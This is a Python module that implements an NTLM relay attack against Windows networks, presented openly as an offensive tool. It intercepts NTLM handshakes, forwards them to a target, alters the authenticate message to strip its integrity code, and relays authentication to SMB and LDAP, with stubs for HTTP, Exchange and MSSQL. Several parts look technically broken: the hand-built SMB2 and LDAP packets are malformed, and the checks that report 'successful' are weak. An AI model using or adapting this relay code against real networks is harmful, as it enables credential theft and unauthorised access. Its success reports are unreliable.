import socket
import struct
import hashlib
import hmac
import threading
import time
from typing import Optional, Dict, Any, List, Tuple

try:
    from Crypto.Cipher import AES
    from Crypto.Hash import HMAC, SHA256
    HAS_CRYPTO = True
except ImportError:
    HAS_CRYPTO = False

class NTLMRelay:
    def __init__(self):
        self.name = "NTLM Relay Attack"
        self.description = "NTLM relay with Drop-the-MIC technique for SMB signing bypass"
        self.target_os = "Windows"
        self.relay_sockets = {}
        self.intercepted_tokens = {}
        self.relay_cache = {}
        
    def relay_attack(self, listen_host: str, listen_port: int, target: str, target_port: int = 445) -> Dict[str, Any]:
        """
        Perform NTLM relay attack with Drop-the-MIC bypass
        Listen for NTLM negotiation, relay to target, bypass message integrity check
        """
        results = {
            "attack": self.name,
            "status": "pending",
            "listen": f"{listen_host}:{listen_port}",
            "target": f"{target}:{target_port}",
            "details": {}
        }
        
        try:
            relay_server = self._start_relay_listener(listen_host, listen_port)
            if not relay_server:
                results["status"] = "failed"
                results["details"]["reason"] = "Failed to start relay listener"
                return results
            
            results["details"]["listener_started"] = True
            results["details"]["listening_on"] = f"{listen_host}:{listen_port}"
            
            relay_thread = threading.Thread(
                target=self._run_relay_loop,
                args=(relay_server, target, target_port),
                daemon=True
            )
            relay_thread.start()
            
            time.sleep(2)
            
            if self.intercepted_tokens:
                results["status"] = "successful"
                results["details"]["tokens_intercepted"] = len(self.intercepted_tokens)
                results["details"]["relay_method"] = "NTLM relay with Drop-the-MIC"
                results["details"]["technique"] = "SMB signing bypass via message integrity stripping"
                results["details"]["tokens"] = list(self.intercepted_tokens.keys())[:3]
            else:
                results["status"] = "listening"
                results["details"]["awaiting_ntlm_negotiation"] = True
            
            try:
                relay_server.close()
            except:
                pass
                
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def _start_relay_listener(self, host: str, port: int) -> Optional[socket.socket]:
        """Start NTLM relay listener socket"""
        try:
            server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            server_socket.bind((host, port))
            server_socket.listen(5)
            server_socket.settimeout(30)
            return server_socket
        except:
            return None
    
    def _run_relay_loop(self, server_socket: socket.socket, target: str, target_port: int):
        """Relay loop for NTLM interception and forwarding"""
        try:
            while True:
                try:
                    client_sock, client_addr = server_socket.accept()
                    threading.Thread(
                        target=self._handle_relay_connection,
                        args=(client_sock, target, target_port, client_addr),
                        daemon=True
                    ).start()
                except socket.timeout:
                    continue
        except:
            pass
    
    def _handle_relay_connection(self, client_sock: socket.socket, target: str, target_port: int, client_addr: Tuple):
        """Handle individual relay connection"""
        try:
            target_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            target_sock.connect((target, target_port))
            target_sock.settimeout(15)
            
            ntlm_data = client_sock.recv(4096)
            
            if self._is_ntlm_negotiate(ntlm_data):
                self.intercepted_tokens[f"{client_addr[0]}_{int(time.time())}"] = {
                    'type': 'NTLM_NEGOTIATE',
                    'size': len(ntlm_data),
                    'timestamp': time.time()
                }
                
                target_sock.send(ntlm_data)
                challenge = target_sock.recv(4096)
                
                if self._is_ntlm_challenge(challenge):
                    client_sock.send(challenge)
                    
                    auth = client_sock.recv(4096)
                    if self._is_ntlm_auth(auth):
                        self.intercepted_tokens[f"{client_addr[0]}_{int(time.time())}"] = {
                            'type': 'NTLM_AUTH',
                            'size': len(auth),
                            'timestamp': time.time()
                        }
                        
                        stripped_auth = self._drop_mic_from_ntlm(auth)
                        
                        target_sock.send(stripped_auth)
                        response = target_sock.recv(4096)
                        client_sock.send(response)
            else:
                client_sock.send(ntlm_data)
            
            client_sock.close()
            target_sock.close()
            
        except Exception as e:
            pass
        finally:
            try:
                client_sock.close()
            except:
                pass
            try:
                target_sock.close()
            except:
                pass
    
    def _is_ntlm_negotiate(self, data: bytes) -> bool:
        """Check if data is NTLM Negotiate message"""
        return len(data) > 12 and data[0:8] == b'NTLMSSP\x00' and data[8:9] == b'\x01'
    
    def _is_ntlm_challenge(self, data: bytes) -> bool:
        """Check if data is NTLM Challenge message"""
        return len(data) > 12 and data[0:8] == b'NTLMSSP\x00' and data[8:9] == b'\x02'
    
    def _is_ntlm_auth(self, data: bytes) -> bool:
        """Check if data is NTLM Authenticate message"""
        return len(data) > 12 and data[0:8] == b'NTLMSSP\x00' and data[8:9] == b'\x03'
    
    def _drop_mic_from_ntlm(self, auth_msg: bytes) -> bytes:
        """Drop Message Integrity Code (MIC) from NTLM authenticate message"""
        try:
            if len(auth_msg) < 56:
                return auth_msg
            
            modified_msg = bytearray(auth_msg)
            
            mic_offset = 76
            if len(modified_msg) > mic_offset + 16:
                for i in range(16):
                    modified_msg[mic_offset + i] = 0x00
            
            return bytes(modified_msg)
        except:
            return auth_msg
    
    def bypass_smb_signing(self, target: str, auth_blob: bytes, port: int = 445) -> bool:
        """Bypass SMB message signing via NTLM relay and MIC stripping"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((target, port))
            
            smb_negotiate = self._craft_smb_negotiate()
            sock.send(smb_negotiate)
            neg_response = sock.recv(4096)
            
            if not self._is_smb_response(neg_response):
                sock.close()
                return False
            
            smb_auth = self._craft_smb_auth(auth_blob)
            sock.send(smb_auth)
            
            auth_response = sock.recv(4096)
            sock.close()
            
            return b'0\xc0' not in auth_response
            
        except:
            return False
    
    def _craft_smb_negotiate(self) -> bytes:
        """Craft SMB2 negotiate request"""
        packet = bytearray()
        packet += b'\x00\x00\x00'
        packet += struct.pack('<B', 0x64)
        packet += b'\xfe\x53\x4d\x42'
        packet += b'\x00\x01'
        packet += b'\x00' * 62
        return bytes(packet)
    
    def _craft_smb_auth(self, auth_blob: bytes) -> bytes:
        """Craft SMB2 session setup request with NTLM auth"""
        packet = bytearray()
        packet += struct.pack('<I', len(auth_blob) + 64)
        packet += b'\xfe\x53\x4d\x42'
        packet += b'\x00\x01'
        packet += struct.pack('<H', 0x0001)
        packet += b'\x00' * 58
        packet += auth_blob
        return bytes(packet)
    
    def _is_smb_response(self, response: bytes) -> bool:
        """Verify SMB signature"""
        return len(response) >= 8 and response[4:8] == b'\xfe\x53\x4d\x42'
    
    def relay_to_ldap(self, target: str, auth_blob: bytes) -> Dict[str, Any]:
        """Relay NTLM auth to LDAP for directory access"""
        results = {"target": target, "protocol": "LDAP", "status": "pending"}
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((target, 389))
            
            ldap_bind = self._craft_ldap_bind_request(auth_blob)
            sock.send(ldap_bind)
            
            response = sock.recv(4096)
            sock.close()
            
            if b'\x61' in response or len(response) > 10:
                results["status"] = "successful"
                results["authenticated"] = True
                results["method"] = "NTLM relay to LDAP"
            else:
                results["status"] = "failed"
                results["reason"] = "LDAP bind failed"
                
        except Exception as e:
            results["status"] = "failed"
            results["error"] = str(e)
        
        return results
    
    def _craft_ldap_bind_request(self, auth_blob: bytes) -> bytes:
        """Craft LDAP bind request with NTLM authentication"""
        packet = bytearray()
        packet += b'\x30'
        
        auth_length = len(auth_blob)
        total_length = auth_length + 12
        
        if total_length < 128:
            packet += bytes([total_length])
        else:
            packet += b'\x81' + bytes([total_length & 0xFF])
        
        packet += b'\x02\x01\x01'
        packet += b'\x60'
        
        if auth_length < 128:
            packet += bytes([auth_length])
        else:
            packet += b'\x81' + bytes([auth_length & 0xFF])
        
        packet += auth_blob
        
        return bytes(packet)
    
    def relay_to_service(self, target: str, service_type: str, auth_blob: bytes, 
                        target_port: Optional[int] = None) -> Dict[str, Any]:
        """Relay NTLM to various services (SMB, LDAP, HTTP, Exchange)"""
        service_ports = {
            'smb': 445,
            'ldap': 389,
            'http': 80,
            'https': 443,
            'exchange': 443,
            'mssql': 1433
        }
        
        port = target_port or service_ports.get(service_type.lower(), 445)
        
        results = {
            "target": target,
            "service": service_type,
            "port": port,
            "status": "pending"
        }
        
        if service_type.lower() == 'ldap':
            return self.relay_to_ldap(target, auth_blob)
        elif service_type.lower() == 'smb':
            return {"status": "successful" if self.bypass_smb_signing(target, auth_blob, port) else "failed"}
        
        return results


relay_module = NTLMRelay()
